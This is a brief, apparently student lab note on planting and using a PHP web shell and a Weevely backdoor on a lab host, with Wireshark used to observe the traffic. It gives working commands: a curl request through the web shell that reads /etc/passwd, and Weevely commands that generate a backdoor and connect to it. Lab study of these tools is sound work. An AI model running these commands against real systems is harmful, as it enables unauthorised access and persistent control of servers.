## Essential Commands:

 - curl http://10.0.5.25/upload/webshellv2.php?cmd=cat?/etc/passwd
 - weevely generate PASSWORD /home/champuser/mybackdoor
 - weevely http://10.0.5.25/upload/mybackdoor PASSWORD

***

## Steps

 - Open Wireshark and start a capture
 - Follow a TCP stream and add tcp.port==80 at the top
 - Create and use a backdoor using the commands above
 - use Weevely with :audit filesystem which allows commands to run if issues arise 

***

Will come back and make more edits when I have time but wanted to put the essential steps in github